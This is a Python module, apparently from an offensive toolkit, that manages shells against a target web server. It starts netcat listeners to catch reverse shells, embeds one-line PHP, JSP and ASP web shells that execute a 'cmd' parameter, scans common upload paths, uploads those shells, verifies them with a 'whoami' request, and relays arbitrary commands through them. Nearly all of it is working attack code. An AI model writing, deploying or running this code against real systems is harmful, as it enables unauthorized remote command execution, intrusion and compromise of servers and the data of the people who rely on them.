# src/shell_manager.py
import subprocess
import threading
import time
import os
import requests
from urllib.parse import urljoin

class ShellManager:
    def __init__(self, lhost, lport=4444):
        self.lhost = lhost
        self.lport = lport
        self.active_shells = {}
        self.listeners = {}
        
    def start_listener(self, shell_id="default"):
        """Start a netcat listener"""
        print(f"[Shell] Starting listener {shell_id} on {self.lhost}:{self.lport}")
        
        try:
            # Start netcat listener
            process = subprocess.Popen(
                ['nc', '-lvnp', str(self.lport)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                stdin=subprocess.PIPE,
                text=True
            )
            
            self.listeners[shell_id] = {
                'process': process,
                'port': self.lport,
                'start_time': time.time()
            }
            
            # Start thread to monitor listener
            monitor_thread = threading.Thread(target=self._monitor_listener, args=(shell_id,))
            monitor_thread.daemon = True
            monitor_thread.start()
            
            return True
            
        except Exception as e:
            print(f"[-] Failed to start listener: {e}")
            return False
    
    def _monitor_listener(self, shell_id):
        """Monitor listener for connections"""
        listener = self.listeners.get(shell_id)
        if not listener:
            return
        
        process = listener['process']
        
        try:
            # Check if process is still running
            while process.poll() is None:
                time.sleep(1)
                
                # Check for output (connection established)
                output = process.stdout.readline()
                if output and 'connect' in output.lower():
                    print(f"[!] Shell connection established on listener {shell_id}")
                    self.active_shells[shell_id] = {
                        'status': 'active',
                        'connect_time': time.time(),
                        'listener_port': listener['port']
                    }
                    
        except Exception as e:
            print(f"[-] Listener monitoring failed: {e}")
    
    def stop_listener(self, shell_id="default"):
        """Stop a listener"""
        if shell_id in self.listeners:
            self.listeners[shell_id]['process'].terminate()
            del self.listeners[shell_id]
            print(f"[Shell] Stopped listener {shell_id}")
    
    def send_command(self, shell_url, command):
        """Send command to web shell"""
        try:
            if '?' in shell_url:
                exploit_url = f"{shell_url}&cmd={requests.utils.quote(command)}"
            else:
                exploit_url = f"{shell_url}?cmd={requests.utils.quote(command)}"
            
            response = requests.get(exploit_url, timeout=10)
            return response.text
            
        except Exception as e:
            return f"Error: {e}"
    
    def deploy_web_shell(self, target_url, upload_url=None):
        """Deploy a web shell to the target"""
        shells = {
            'php_shell.php': '<?php system($_GET["cmd"]); ?>',
            'php_shell2.php': '<?php echo shell_exec($_GET["cmd"]); ?>',
            'jsp_shell.jsp': '<%@ page import="java.util.*" %>\n<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>',
            'asp_shell.asp': '<%@ Page Language="C#" %>\n<% System.Diagnostics.Process.Start(Request["cmd"]); %>'
        }
        
        print("[Shell] Attempting to deploy web shell...")
        
        # If no upload URL provided, try common ones
        if not upload_url:
            upload_urls = [
                '/upload.php', '/admin/upload.php', '/image/upload.php',
                '/upload.aspx', '/upload.jsp', '/file/upload'
            ]
            
            for url in upload_urls:
                test_url = urljoin(target_url, url)
                try:
                    response = requests.get(test_url, timeout=5)
                    if response.status_code == 200:
                        upload_url = test_url
                        break
                except:
                    continue
        
        if not upload_url:
            print("[-] No upload URL found")
            return None
        
        # Try to upload each shell type
        for filename, content in shells.items():
            try:
                files = {'file': (filename, content, 'application/octet-stream')}
                data = {'submit': 'upload'}
                
                response = requests.post(upload_url, files=files, data=data, timeout=10)
                
                if response.status_code == 200:
                    # Try to access the shell
                    shell_urls = [
                        urljoin(target_url, f'uploads/{filename}'),
                        urljoin(target_url, f'upload/{filename}'),
                        urljoin(target_url, f'files/{filename}'),
                        urljoin(target_url, f'images/{filename}'),
                        urljoin(target_url, filename)
                    ]
                    
                    for shell_url in shell_urls:
                        try:
                            test_response = requests.get(f"{shell_url}?cmd=whoami", timeout=5)
                            if test_response.status_code == 200:
                                print(f"[!] Web shell deployed: {shell_url}")
                                return shell_url
                        except:
                            continue
                            
            except Exception as e:
                continue
        
        print("[-] Failed to deploy web shell")
        return None
    
    def get_shell_status(self):
        """Get status of all shells"""
        status = {
            'listeners': {},
            'web_shells': {},
            'reverse_shells': self.active_shells
        }
        
        for shell_id, listener in self.listeners.items():
            status['listeners'][shell_id] = {
                'port': listener['port'],
                'running': listener['process'].poll() is None
            }
        
        return status
    
    def cleanup(self):
        """Clean up all listeners"""
        for shell_id in list(self.listeners.keys()):
            self.stop_listener(shell_id)
        
        print("[Shell] Cleanup completed")

if __name__ == "__main__":
    # Example usage
    manager = ShellManager("127.0.0.1", 4444)
    if manager.start_listener():
        print("Listener started successfully")
        time.sleep(2)
        print("Shell status:", manager.get_shell_status())
        manager.cleanup()